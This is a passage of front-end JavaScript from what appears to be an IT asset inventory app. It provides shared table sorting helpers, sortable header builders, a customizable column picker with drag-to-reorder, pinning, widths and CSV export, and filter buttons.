  }).filter(Boolean);
  if (!rows.length) return '';
  return `<div class="full"><span class="cell-sub">${esc(t('hw.d.secCustom'))}</span></div>${rows.join('')}`;
}

/* ---------- Shared column sorting (hardware list, assign pickers, …) ---------- */

/** Locale + numeric compare for A→Z / 1→9 (and desc). */
function localeCmp(a, b) {
  return String(a ?? '').localeCompare(String(b ?? ''), undefined, { numeric: true, sensitivity: 'base' });
}

/**
 * Clickable sortable `<th>` matching the hardware inventory pattern.
 * Uses `data-sort` / `data-order` on the button for handlers.
 */
function sortThHtml(key, label, sortKey, sortOrder, extraClass = '') {
  const active = sortKey === key;
  const icon = !active ? 'unfold_more' : (sortOrder === 'desc' ? 'arrow_downward' : 'arrow_upward');
  const nextOrder = active && sortOrder === 'asc' ? 'desc' : 'asc';
  const aria = active
    ? (sortOrder === 'asc' ? (t('hw.sortAsc') || 'Sorted ascending') : (t('hw.sortDesc') || 'Sorted descending'))
    : `${t('hw.sortBy') || 'Sort by'} ${label}`;
  const cls = ['hw-col-sort', extraClass, active ? 'is-sorted' : ''].filter(Boolean).join(' ');
  return `<th class="${cls}" aria-sort="${active ? (sortOrder === 'asc' ? 'ascending' : 'descending') : 'none'}">
    <button type="button" class="th-sort${active ? ' is-active' : ''}" data-sort="${esc(key)}" data-order="${esc(nextOrder)}" title="${esc(aria)}" aria-label="${esc(aria)}">
      <span>${esc(label)}</span>
      <span class="ms sort-ind" aria-hidden="true">${icon}</span>
    </button>
  </th>`;
}

/**
 * Stable client-side sort. `getValue(item, key)` returns the compare string/number.
 * Optional `tieKey` (string field or fn) breaks ties.
 */
function sortByKey(list, key, order, getValue, tieKey = null) {
  const mul = order === 'desc' ? -1 : 1;
  const tieOf = (row) => {
    if (!tieKey) return '';
    if (typeof tieKey === 'function') return tieKey(row);
    return row[tieKey];
  };
  return (list || []).slice().sort((a, b) => {
    const c = localeCmp(getValue(a, key), getValue(b, key));
    if (c) return c * mul;
    return localeCmp(tieOf(a), tieOf(b)) * mul;
  });
}

/** Common asset field extractor for inventory / assign pickers. */
function assetFieldSortValue(x, key) {
  switch (key) {
    case 'brand':
    case 'name':
      return `${x.brand || ''} ${x.model || ''}`.trim().toLowerCase();
    case 'category':
      return String(x.category || '').toLowerCase();
    case 'serialNumber':
      return String(x.serialNumber || '').toLowerCase();
    case 'tagSn':
      return `${x.assetTag || ''} ${x.serialNumber || ''}`.trim().toLowerCase();
    case 'mac':
      return String(x.macEthernet || x.macWifi || '').toLowerCase();
    case 'location':
      return String(x.location || '').toLowerCase();
    case 'status':
      return String(x.status || '').toLowerCase();
    case 'assetTag':
    default:
      return String(x.assetTag || '').toLowerCase();
  }
}

function lineFieldSortValue(l, key) {
  switch (key) {
    case 'operator':
      return String(l.operator || '').toLowerCase();
    case 'plan':
      return String(l.plan || '').toLowerCase();
    case 'simSerial':
      return String(l.simSerial || '').toLowerCase();
    case 'phoneNumber':
    default:
      return String(l.phoneNumber || '').toLowerCase();
  }
}

/** Wire `.th-sort` clicks inside `root`; `onSort(key, order)` receives next sort. */
function bindSortHeaders(root, onSort) {
  if (!root || typeof onSort !== 'function') return;
  root.addEventListener('click', (e) => {
    const btn = e.target.closest('button.th-sort');
    if (!btn || !root.contains(btn)) return;
    e.preventDefault();
    e.stopPropagation();
    const key = btn.dataset.sort;
    const order = btn.dataset.order === 'desc' ? 'desc' : 'asc';
    if (key) onSort(key, order);
  });
}

/* ---- Shared clickable table-header sorting ---- */
function tableSortLoad(storageKey, allowed, fallback) {
  const fb = fallback || { sort: 'name', order: 'asc' };
  try {
    const raw = JSON.parse(localStorage.getItem(storageKey) || 'null');
    if (raw && allowed.has(raw.sort)) {
      return { sort: raw.sort, order: raw.order === 'desc' ? 'desc' : 'asc' };
    }
  } catch { /* private mode */ }
  return { sort: fb.sort, order: fb.order === 'desc' ? 'desc' : 'asc' };
}

function tableSortSave(storageKey, sort, order) {
  try { localStorage.setItem(storageKey, JSON.stringify({ sort, order })); } catch { /* ignore */ }
}

function tableSortResolve(params, { allowed, storageKey, defaultSort, defaultOrder }) {
  const pref = tableSortLoad(storageKey, allowed, { sort: defaultSort, order: defaultOrder || 'asc' });
  const sort = allowed.has(params && params.sort) ? params.sort : pref.sort;
  const order = (params && (params.order === 'asc' || params.order === 'desc'))
    ? params.order
    : ((params && params.sort) ? 'asc' : pref.order);
  return { sort, order };
}

function tableSortNext(active, currentOrder) {
  return active && currentOrder === 'asc' ? 'desc' : 'asc';
}

function tableSortToggle(state, clickedKey) {
  const active = state.sort === clickedKey;
  return { sort: clickedKey, order: tableSortNext(active, state.order) };
}

/** HTML for a sortable <th> button. */
function tableSortTh(key, label, { sort, order, extraClass = '', scope = '' } = {}) {
  const active = sort === key;
  const icon = !active ? 'unfold_more' : (order === 'desc' ? 'arrow_downward' : 'arrow_upward');
  const nextOrder = tableSortNext(active, order);
  const aria = active
    ? (order === 'asc' ? (t('hw.sortAsc') || 'Sorted ascending') : (t('hw.sortDesc') || 'Sorted descending'))
    : `${t('hw.sortBy') || 'Sort by'} ${label}`;
  const cls = ['col-sort', extraClass, active ? 'is-sorted' : ''].filter(Boolean).join(' ');
  const scopeAttr = scope ? ` data-sort-scope="${esc(scope)}"` : '';
  return `<th class="${cls}" aria-sort="${active ? (order === 'asc' ? 'ascending' : 'descending') : 'none'}">
    <button type="button" class="th-sort${active ? ' is-active' : ''}" data-sort="${esc(key)}" data-order="${esc(nextOrder)}"${scopeAttr} title="${esc(aria)}" aria-label="${esc(aria)}">
      <span>${esc(label)}</span>
      <span class="ms sort-ind" aria-hidden="true">${icon}</span>
    </button>
  </th>`;
}

/**
 * Reusable customizable columns for any list table.
 *
 *   const cols = columnPicker({
 *     storageKey: 'itacm_cols_assets',
 *     columns: [
 *       { key:'assetTag', label:'Asset ID', mandatory:true, sortKey:'assetTag', render:(x)=>… },
 *       { key:'cpu', label:'CPU', default:false, render:(x)=>esc(x.specs?.cpu||'—'), csv:(x)=>x.specs?.cpu||'' },
 *       …
 *     ],
 *     onChange: () => repaintTable(),
 *   });
 *
 * The view calls cols.gearHtml() in its toolbar, cols.mountGear(root) once, then
 * cols.headerCells({sort,order}) / cols.bodyCells(row) inside the (re-rendered)
 * table, and cols.csv(rows) for export. Mandatory columns are always shown.
 */
function columnPicker({ storageKey, columns, onChange } = {}) {
  const all = Array.isArray(columns) ? columns : [];
  const byKey = new Map(all.map((c) => [c.key, c]));
  const allKeys = all.map((c) => c.key);
  const defaultOrder = () => allKeys.slice();
  const defaultVisible = () => new Set(all.filter((c) => c.mandatory || c.default !== false).map((c) => c.key));

  // State: `order` (display order of every column) + `visible` (shown set). Both
  // persist under one key. A legacy value (array of visible keys) still loads.
  let order;
  let visible;
  let pinned = null;
  let widths = {};
  const legacy = storageKey;
  storageKey += ':' + (Auth.profile?.uid || Auth.profile?.id || 'guest');
  try {
    const raw = JSON.parse(localStorage.getItem(storageKey) || localStorage.getItem(legacy) || 'null');
    if (Array.isArray(raw)) { visible = new Set(raw); order = defaultOrder(); }
    else if (raw && typeof raw === 'object') {
      pinned = byKey.has(raw.pinned) ? raw.pinned : null;
      widths = raw.widths && typeof raw.widths === 'object' ? raw.widths : {};
      visible = new Set(Array.isArray(raw.v) ? raw.v : [...defaultVisible()]);
      order = Array.isArray(raw.o) ? raw.o.filter((k) => byKey.has(k)) : defaultOrder();
    } else { visible = defaultVisible(); order = defaultOrder(); }
  } catch { visible = defaultVisible(); order = defaultOrder(); }
  for (const k of allKeys) if (!order.includes(k)) order.push(k); // new columns appended
  order = order.filter((k) => byKey.has(k));
  all.forEach((c) => { if (c.mandatory) visible.add(c.key); }); // mandatory can't be off

  const save = () => { try { localStorage.setItem(storageKey, JSON.stringify({ v: [...visible], o: order, pinned, widths })); } catch { /* private mode */ } };
  const ordered = () => order.map((k) => byKey.get(k)).filter(Boolean);
  const visibleColumns = () => ordered().filter((c) => visible.has(c.key))
    .sort((a,b)=>Number(b.key===pinned)-Number(a.key===pinned));
  const width = c => Math.max(80,Math.min(600,parseInt(widths[c.key],10)||0));
  const attrs = c => (pinned===c.key?' data-frozen':'') +
    (widths[c.key] ? ` style="width:${width(c)}px;min-width:${width(c)}px;max-width:${width(c)}px"` : '');
  const stripTags = (html) => String(html == null ? '' : html).replace(/<[^>]*>/g, '').replace(/\s+/g, ' ').trim();

  const rowHtml = (c) => `<div class="col-picker-row" draggable="true" data-colkey="${esc(c.key)}">
      <span class="ms col-grip" aria-hidden="true">drag_indicator</span>
      <input type="checkbox" data-colcb="${esc(c.key)}" ${visible.has(c.key) ? 'checked' : ''} ${c.mandatory ? 'disabled' : ''}>
      <span class="grow">${esc(c.label)}</span>
      <input type="number" min="80" max="600" step="10" aria-label="${esc(c.label+' · '+t('ws.width'))}" data-width="${esc(c.key)}" placeholder="px" value="${widths[c.key]?width(c):''}">
      <button type="button" class="icon-btn" data-pin="${esc(c.key)}" aria-label="${esc(c.label+' · '+t('ws.pin'))}" aria-pressed="${pinned===c.key}"><span class="ms">push_pin</span></button></div>`;

  return {
    visibleColumns,
    isVisible: (key) => visible.has(key),

    /** ⚙ button + hidden popover (drop into the toolbar). */
    gearHtml() {
      return `<div class="col-picker">
        <button type="button" class="btn btn-outline" data-colgear title="${esc(t('cols.customize') || 'Columns')}" aria-label="${esc(t('cols.customize') || 'Columns')}"><span class="ms">tune</span></button>
        <div class="col-picker-pop hidden" data-colpop role="menu">
          <div class="col-picker-head">${esc(t('cols.heading') || 'Columns')} <span class="col-picker-hint">${esc(t('cols.dragHint') || 'drag to reorder')}</span></div>
          <div class="col-picker-list" data-collist>${ordered().map(rowHtml).join('')}</div>
          <button type="button" class="col-picker-reset" data-colreset>${esc(t('cols.reset') || 'Reset to default')}</button>
        </div>
      </div>`;
    },

    /** Wire open/close + toggle + drag-to-reorder. Call once after mount. */
    mountGear(root) {
      const gear = root.querySelector('[data-colgear]');
      const pop = root.querySelector('[data-colpop]');
      const list = pop && pop.querySelector('[data-collist]');
      if (!gear || !pop || !list) return;
      // Elevate the whole picker while open so the popover clears sticky table
      // cells (which sit in their own stacking context) — mirrors `.msel.open`.
      const picker = gear.closest('.col-picker');
      const syncOpen = () => { if (picker) picker.classList.toggle('open', !pop.classList.contains('hidden')); };
      gear.addEventListener('click', (e) => { e.stopPropagation(); pop.classList.toggle('hidden'); syncOpen(); });
      pop.addEventListener('click', (e) => e.stopPropagation());
      document.addEventListener('click', () => { pop.classList.add('hidden'); syncOpen(); });

      list.addEventListener('click',e=>{
        const pin=e.target.closest('[data-pin]');
        if(!pin)return;
        pinned=pinned===pin.dataset.pin?null:pin.dataset.pin;
        if(pinned) visible.add(pinned);
        list.innerHTML=ordered().map(rowHtml).join('');
        save(); onChange?.();
      });
      // Show / hide a column.
      list.addEventListener('change', (e) => {
        if (e.target.matches('[data-width]')) {
          const k=e.target.dataset.width;
          if(e.target.value) e.target.value=widths[k]=Math.min(600,Math.max(80,Number(e.target.value)));
          else delete widths[k];
          save();onChange?.();return;
        }
        const cb = e.target.closest('[data-colcb]');
        if (!cb) return;
        if (cb.checked) visible.add(cb.dataset.colcb); else visible.delete(cb.dataset.colcb);
        save();
        if (typeof onChange === 'function') onChange();
      });

      // Drag to reorder (desktop). Touch devices keep the current order.
      const rowAfter = (y) => [...list.querySelectorAll('.col-picker-row:not(.dragging)')]
        .reduce((closest, row) => {
          const box = row.getBoundingClientRect();
          const offset = y - box.top - box.height / 2;
          return (offset < 0 && offset > closest.offset) ? { offset, el: row } : closest;
        }, { offset: -Infinity, el: null }).el;
      list.addEventListener('dragstart', (e) => {
        const row = e.target.closest('.col-picker-row');
        if (!row) return;
        row.classList.add('dragging');
        if (e.dataTransfer) e.dataTransfer.effectAllowed = 'move';
      });
      list.addEventListener('dragover', (e) => {
        e.preventDefault();
        const dragging = list.querySelector('.dragging');
        if (!dragging) return;
        const after = rowAfter(e.clientY);
        if (after == null) list.appendChild(dragging);
        else list.insertBefore(dragging, after);
      });
      list.addEventListener('dragend', () => {
        const dragging = list.querySelector('.dragging');
        if (dragging) dragging.classList.remove('dragging');
        order = [...list.querySelectorAll('.col-picker-row')].map((r) => r.dataset.colkey);
        save();
        if (typeof onChange === 'function') onChange();
      });

      const reset = pop.querySelector('[data-colreset]');
      if (reset) reset.addEventListener('click', () => {
        order = defaultOrder(); pinned=null; widths={};
        visible = defaultVisible();
        list.innerHTML = ordered().map(rowHtml).join('');
        save();
        if (typeof onChange === 'function') onChange();
      });
    },

    /** <th> cells for the visible columns (sortable ones use the sort header). */
    headerCells(sortState = {}) {
      return visibleColumns().map((c) => (c.sortKey
        ? tableSortTh(c.sortKey, c.label, { sort: sortState.sort, order: sortState.order, extraClass: c.thClass || '' })
        : `<th class="${esc(c.thClass || '')}">${esc(c.label)}</th>`).replace('<th', '<th'+attrs(c))).join('');
    },

    /** <td> cells for one row. */
    bodyCells(row) {
      return visibleColumns().map((c) => `<td${attrs(c)} class="${esc(c.tdClass || '')}">${c.render ? c.render(row) : ''}</td>`).join('');
    },

    /** { head:[labels], rows:[[cell,…]] } for CSV export of the visible columns. */
    csv(rows) {
      const cols = visibleColumns();
      return {
        head: cols.map((c) => c.label),
        rows: (rows || []).map((r) => cols.map((c) => (c.csv ? c.csv(r) : stripTags(c.render ? c.render(r) : '')))),
      };
    },
  };
}

function tableSortCmp(va, vb, type) {
  if (type === 'number') {
    const na = Number(va); const nb = Number(vb);
    const aOk = Number.isFinite(na); const bOk = Number.isFinite(nb);
    if (aOk && bOk) return na - nb;
    if (aOk) return -1;
    if (bOk) return 1;
    return 0;
  }
  if (type === 'date') {
    const ta = va ? new Date(va).getTime() : NaN;
    const tb = vb ? new Date(vb).getTime() : NaN;
    const aOk = Number.isFinite(ta); const bOk = Number.isFinite(tb);
    if (aOk && bOk) return ta - tb;
    if (aOk) return -1;
    if (bOk) return 1;
    return 0;
  }
  return String(va == null ? '' : va).localeCompare(String(vb == null ? '' : vb), undefined, {
    numeric: true, sensitivity: 'base',
  });
}

/**
 * Sort a list by column key.
 * getters: { key: (row) => value } or { key: { get, type } }
 */
function tableSortBy(list, key, order, getters) {
  const spec = getters[key] || getters._default;
  if (!spec) return list.slice();
  const get = typeof spec === 'function' ? spec : spec.get;
  const type = typeof spec === 'function' ? 'text' : (spec.type || 'text');
  const mul = order === 'desc' ? -1 : 1;
  const tie = getters._tie || ((r) => String(r.id || ''));
  return list.slice().sort((a, b) => {
    const c = tableSortCmp(get(a), get(b), type);
    if (c) return c * mul;
    return tableSortCmp(tie(a), tie(b), 'text') * mul;
  });
}

function operationFilters(options,selected){
  return `<div class="op-filters">${options.map(([key,icon,label,n])=>`
    <button type="button" data-op-filter="${key}" aria-pressed="${selected===key}">
      <span class="ms">${icon}</span><span>${esc(t(label))}</span><b>${n}</b>
    </button>`).join('')}</div>`;
}
function bindOperationFilters(el,find){
  const filters=el.querySelectorAll('[data-op-filter]');
  filters.forEach(button=>button.onclick=()=>{
    filters.forEach(b=>b.setAttribute('aria-pressed',String(b===button)));
    find.dispatchEvent(new Event('input'));
  });
  find.dispatchEvent(new Event('input'));
}
